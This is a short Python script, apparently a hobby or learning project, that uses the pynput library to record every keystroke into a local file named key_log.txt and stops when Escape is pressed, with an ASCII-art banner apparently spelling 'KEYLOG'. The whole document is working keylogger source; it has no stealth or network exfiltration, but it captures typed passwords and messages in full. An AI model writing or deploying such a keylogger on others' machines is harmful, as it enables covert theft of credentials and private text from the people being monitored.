from pynput.keyboard import Listener, Key

log_file = "key_log.txt"


def banner():
    print(
        r"""
   ▄█    █▄     ▄████████ ▄██   ▄      ▄█        ▄██████▄     ▄██████▄ 
  ███    ███   ███    ███ ███   ██▄   ███       ███    ███   ███    ███
  ███    ███   ███    █▀  ███▄▄▄███   ███       ███    ███   ███    ███
 ▄███▄▄▄▄███▄▄ ███        ▀▀▀▀▀▀███   ███       ███    ███   ███    ███
▀▀███▀▀▀▀███▀  ███        ▄██   ███   ███       ███    ███   ███    ███
  ███    ███   ███    █▄  ███   ███   ███       ███    ███   ███    ███
  ███    ███   ███    ███ ███   ███   ███▄▄▄    ███    ███   ███    ███
  ███    █▀    ████████▀   ▀█████▀    █████▄▄▄  ▀██████▀     ▀██████▀ 
"""
    )


banner()


def on_press(key):
    with open(log_file, "a") as f:
        try:
            f.write(f"{key.char}")
        except AttributeError:
            f.write(f"[{key}]")
            
            
    if key == Key.esc:
            print("\n[INFO] Listener stopped by user.")
            return False


with Listener(on_press=on_press) as listener:
    listener.join()
